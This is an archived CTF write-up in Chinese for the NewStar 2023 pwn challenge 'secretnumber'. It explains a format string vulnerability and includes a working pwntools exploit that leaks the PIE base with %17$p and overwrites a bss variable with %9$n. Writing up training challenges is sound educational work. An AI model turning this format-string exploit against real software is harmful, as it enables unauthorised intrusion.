---
title: newstar2023 week2 - secretnumber
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/10/03/W2_secretnumber
published_at: '2023-10-03'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:fa253caeb39c0997d983a1f6449ffae3119c0547f5826eb1ca29fb151334854b
---

> **原文标题**：newstar2023 week2 - secretnumber
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/10/03/W2_secretnumber>
> **发布日期**：2023-10-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`secretnumber`, 保护全开
ghidra分析为64位程序

## 解题思路

输入1后可以触发格式化字符串漏洞，由于secret数字放在bss上，所以可以先获得地址，
在写入小数字覆盖，然后输入非1数字进入猜数字环节，输入覆盖的数字即可

## EXPLOIT

```iseeu
from pwn import *
sh = remote('node4.buuoj.cn', 29392)

# payload 1
sh.sendline(b'1')
sh.sendlineafter(b'it', b'%17$p') # locate main to get pieBase

sh.recvuntil(b'gift:\n')
pieBase = int(sh.recvline()[:14], 16) - 0x12f5
secretAddr = pieBase + 0x404c

sh.sendline(b'1')
sh.sendlineafter(b'it', b'pad_%9$n' + p64(secretAddr)) # arg8: pad_%9$n, arg9: secretAddr

sh.sendlineafter(b'/1)', b'0')
sh.sendlineafter(b'number', b'4')
sh.interactive()
```

Done.
